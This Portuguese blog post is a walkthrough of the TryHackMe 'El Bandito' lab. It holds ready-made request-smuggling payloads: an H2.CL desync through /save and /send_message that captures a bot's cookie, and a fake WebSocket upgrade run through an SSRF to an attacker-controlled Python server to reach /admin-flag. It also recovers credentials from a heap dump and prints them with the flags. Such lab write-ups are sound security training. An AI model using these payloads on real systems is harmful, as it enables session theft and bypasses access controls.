---
layout: post
title: "El Bandito — HTTP Request Smuggling"
description: "Exploração de HTTP Request Smuggling, H2.CL e falso upgrade de WebSocket na room El Bandito, do TryHackMe."
date: 2026-12-26
categories: [writeup]
tags: [tryhackme, http-smuggling, http2, websocket, ssrf, nginx]
---

Essa room do TryHackMe foi feita para praticar a técnica de HTTP Request Smuggling. Confesso que fiquei perdido no começo e precisei revisar a aula para entender melhor o que estava acontecendo. O que foi bom na verdade, porque acabei entendendo melhor a técnica.

Apesar de ter demorado um pouco para completar a room, o caminho principal é relativamente simples quando entendemos a função de cada aplicação.

> **Aviso:** este walkthrough documenta um laboratório autorizado. Os IPs, cookies e valores de sessão foram substituídos por placeholders, porque mudam quando a máquina é reiniciada.

## Resumo

HTTP Request Smuggling ocorre quando o frontend e o backend interpretam de forma diferente os limites de uma requisição HTTP. Essa divergência pode permitir que uma segunda requisição seja escondida dentro da primeira, desincronizando a conexão e fazendo o backend processar uma requisição que não foi enviada diretamente pelo cliente.

Nesta room havia um único alvo, com aplicações nas portas 80 e 8080, e duas flags. Havia mais de um caminho possível para obter as credenciais: elas apareciam tanto no heap dump quanto no endpoint protegido /admin-creds.

## Reconhecimento

O Nmap mostrou duas aplicações web:

- Porta 80: HTTPS com HTTP/2, servida pelo El Bandito Server e atrás de um proxy Varnish.
- Porta 8080: HTTP/1.1, com Nginx na frente e uma aplicação Spring Boot no backend, identificada pelo header X-Application-Context: application:8081.

~~~bash
nmap -Pn -sV -p 80,8080 TARGET
~~~

Usei o Gobuster para enumerar os diretórios nas duas portas:

~~~bash
gobuster dir -u "http://TARGET:8080/" \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,txt,bak,old,zip -t 10

gobuster dir -u "https://TARGET:80/" \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,txt,bak,old,zip -t 10 -k
~~~

O parâmetro -k foi necessário na porta 80 por causa do certificado TLS do laboratório.

Na porta 8080 encontrei, entre outros, os seguintes caminhos:

~~~text
/assets
/services.html
/burn.html
/isOnline
/token
/health
/info
/configprops
/mappings
/heapdump
/admin-creds
/admin-flag
~~~

O endpoint /mappings revelou rotas da aplicação Spring Boot, incluindo /admin-creds e /admin-flag. As duas retornavam 403 quando acessadas diretamente pelo frontend.

Também confirmei alguns endpoints:

~~~text
/health  -> 200 e status UP
/info    -> informações da aplicação
/configprops -> propriedades de configuração
/admin-creds -> 403
/admin-flag  -> 403
~~~

Na porta 80, os caminhos mais interessantes eram:

~~~text
/access  -> 200
/login   -> 405 para GET; aceita POST e OPTIONS
/logout  -> 302
/messages -> 302 sem autenticação
/ping    -> 200, resposta pong
/save    -> 405 para GET; aceita POST e OPTIONS
/static/ -> arquivos estáticos
~~~

## SSRF em /isOnline

A página /services.html fazia chamadas para:

~~~javascript
const serviceURLs = [
  "http://bandito.websocket.thm",
  "http://bandito.public.thm"
];

fetch("/isOnline?url=" + serviceUrl);
~~~

O endpoint /isOnline?url= realizava uma requisição HTTP para o endereço informado. Isso confirmou uma SSRF. Para observar as conexões, usei um servidor Python que escutava HTTP e HTTPS, outra hora eu posto como eu fiz.

~~~bash
python3 lab_server.py
~~~

O servidor recebeu requisições do alvo com User-Agent: okhttp/4.9.3, confirmando que a conexão era feita pelo backend:

~~~text
GET /test.txt HTTP/1.1
Host: ATTACKER_IP:5550
User-Agent: okhttp/4.9.3
~~~

## Heap dump e credenciais

O endpoint /heapdump permitia baixar um dump de memória compactado. Depois de baixar o arquivo, verifiquei o tipo, extraí o conteúdo e procurei marcadores relacionados às credenciais:

~~~bash
file heapdump.hprof.gz
gzip -dk heapdump.hprof.gz

grep -aob 'username:hAckLIEN password:' heapdump.hprof

strings -a -t x heapdump.hprof | \
  grep -iE 'username:hAckLIEN|GET /admin-creds|Host: 0.0.0.0:8081'
~~~

As credenciais encontradas foram:

~~~text
username: hAckLIEN
password: YouCanCatchUsInYourDreams404
~~~

Elas funcionaram no login da aplicação HTTPS da porta 80. Depois da autenticação, o endpoint /messages abriu uma página de chat com /getMessages e /send_message.

## A aplicação de mensagens

O JavaScript do chat buscava as mensagens com:

~~~javascript
fetch("/getMessages")
~~~

E enviava novas mensagens para:

~~~http
POST /send_message HTTP/2
Content-Type: application/x-www-form-urlencoded

data=mensagem
~~~

As mensagens eram armazenadas em um JSON. O código também usava innerHTML para renderizá-las, portanto HTML enviado no chat era interpretado pelo navegador. Esse comportamento confirmou uma injeção de HTML, mas não era o caminho principal da room.

## Confirmando a desincronização em HTTP/2

Depois de revisar a aula, percebi que a porta 80 usava HTTP/2 na frente e fazia downgrade para HTTP/1.1 no backend. O proxy Varnish também aparecia nas respostas, por exemplo:

~~~text
503 Backend fetch failed
Varnish cache server
~~~

Um teste simples usando /save e uma segunda requisição para /ping mostrou que a conexão podia ser desincronizada:

~~~http
POST /save HTTP/2
Host: TARGET:80
Cookie: session=SESSION
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

GET /ping HTTP/1.1
Host: TARGET:80
X-Test: x
~~~

Dependendo do estado da conexão, o resultado era 200, 400 Bad Request ou 503 Backend fetch failed. No Burp, foi importante desabilitar a atualização automática do Content-Length, porque o valor fazia parte do teste.

## Segunda flag: H2.CL usando /save e /send_message

O ponto de leitura disponível na aplicação HTTPS era o próprio chat. Então, em vez de tentar receber a segunda resposta diretamente, usei o desync para deixar uma requisição pendente no backend e fazer com que a próxima requisição do bot fosse anexada ao corpo de /send_message.

Payload usado:

~~~http
POST /save HTTP/2
Host: TARGET:80
Cookie: session=SESSION
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

POST /send_message HTTP/1.1
Host: TARGET:80
Cookie: session=SESSION
Content-Type: application/x-www-form-urlencoded
Content-Length: 700

data=
~~~

O fluxo era:

1. O proxy recebia POST /save com Content-Length: 0.
2. Os bytes seguintes eram interpretados pelo backend como uma segunda requisição.
3. O backend começava a processar POST /send_message.
4. Como o Content-Length interno era 700, ele ficava aguardando o restante do corpo.
5. A próxima requisição do bot era anexada ao valor de data=.
6. O conteúdo capturado podia ser lido com /getMessages.

O bot realizou uma requisição para /access, e o cookie capturado apareceu no chat:

~~~text
cookie: flag=THM{¡!¡RIGHT_ASCENSION_12h_36m_25.46s!¡!}
~~~

Essa foi a segunda flag obtida pela lógica da room. Como as credenciais foram encontradas antes no heap dump, a ordem em que obtive as flags acabou sendo diferente.

## Primeira flag: falso upgrade de WebSocket

Na porta 8080, a página /burn.html usava WebSocket:

~~~javascript
const wsUri =
  (window.location.protocol === "https:" ? "wss://" : "ws://") +
  window.location.host + "/ws";
~~~

O endpoint /isOnline permitia que o backend acessasse um servidor controlado por mim. A ideia foi responder com um falso upgrade para WebSocket e, no mesmo fluxo, inserir uma segunda requisição HTTP para um endpoint protegido.

Para o teste do falso upgrade, o servidor intermediário precisava responder com 101 Switching Protocols:

~~~python
from http.server import BaseHTTPRequestHandler, HTTPServer

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        print(self.requestline)
        for name, value in self.headers.items():
            print(f"{name}: {value}")

        self.send_response(101, "Switching Protocols")
        self.send_header("Upgrade", "websocket")
        self.send_header("Connection", "Upgrade")
        self.end_headers()

server = HTTPServer(("0.0.0.0", 5555), Handler)
server.serve_forever()
~~~

A requisição enviada foi:

~~~http
GET /isOnline?url=http://ATTACKER_IP:5555/ HTTP/1.1
Host: TARGET:8080
Sec-WebSocket-Version: 13
Upgrade: WebSocket
Connection: Upgrade
Sec-WebSocket-Key: nf6dB8Pb/BLinZ7UexUXHg==
Cookie: session=SESSION
Content-Length: 0

GET /admin-flag HTTP/1.1
Host: TARGET:8080
Content-Length: 100
~~~

O servidor intermediário respondeu como se a conexão tivesse sido atualizada para WebSocket. O frontend retornou:

~~~text
HTTP/1.1 101
Connection: upgrade
X-Application-Context: application:8081

HTTP/1.1 200
Content-Type: text/plain
Content-Length: 43

THM{:::MY_DECLINATION:+62°_14'_31.4'':::}
~~~

O mesmo método também permitiu acessar /admin-creds:

~~~text
username:hAckLIEN password:YouCanCatchUsInYourDreams404
~~~

Portanto, a primeira flag veio do falso upgrade de WebSocket combinado com o desync:

~~~text
THM{:::MY_DECLINATION:+62°_14'_31.4'':::}
~~~

## Resultado

O fluxo final ficou assim:

~~~text
Porta 8080
  /isOnline + falso Upgrade: WebSocket
  -> acesso a /admin-flag
  -> primeira flag

Porta 80
  HTTP/2 -> HTTP/1.1
  /save -> /send_message -> /getMessages
  -> cookie do bot
  -> segunda flag
~~~

O principal aprendizado foi que o smuggling não precisa necessariamente devolver duas respostas na mesma requisição. Em alguns cenários, é mais útil deixar uma requisição pendente no backend e usar uma requisição posterior, como a do bot, para completar o corpo e transportar os dados até um endpoint de leitura.

## Avaliação da room

A avaliação destacou três pontos:

- O reconhecimento foi feito em camadas: Nmap, Gobuster e requisições diretas aos endpoints.
- O heap dump foi analisado corretamente, usando busca por marcadores e offsets para recuperar as credenciais.
- Quando o Gobuster HTTPS falhou, o erro deveria ter sido analisado antes de repetir o comando. A causa era o certificado TLS, e a opção -k resolveu o problema.

Esse foi o caminho que fiz. Dei algumas voltas, mas no final consegui entender melhor como o frontend, o proxy e o backend interpretavam as requisições de formas diferentes.

Para aprofundar o tema, consulte também o [guia de HTTP Request Smuggling](https://obscvraa.github.io/notes/guia-http-request-smuggling/).
